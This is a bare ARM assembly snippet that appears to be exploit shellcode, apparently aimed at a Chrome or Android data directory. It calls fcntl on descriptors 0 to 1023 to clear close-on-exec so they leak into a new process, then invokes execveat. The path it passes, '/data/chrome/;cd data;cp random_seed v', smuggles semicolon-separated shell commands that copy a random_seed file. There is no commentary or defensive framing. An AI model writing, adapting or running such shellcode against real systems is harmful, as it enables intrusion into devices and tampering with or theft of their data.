.arm
.syntax unified
.global _start
_start:
    push {r4-r11,lr}
    sub sp, sp, #8
    mov r5, #0
1:
    mov r0, r5
    mov r1, #2
    mov r2, #0
    mov r7, #55
    svc #0
    add r5, r5, #1
    cmp r5, #1024
    blt 1b
    adr r1, path
    str r1, [sp]
    mov r2, #0
    str r2, [sp,#4]
    mvn r0, #0x63
    mov r2, sp
    mov r3, #0
    mov r4, #0
    movw r7, #0x183
    svc #0
    add sp, sp, #8
    pop {r4-r11,pc}
path:
    .asciz "/data/chrome/;cd data;cp random_seed v"
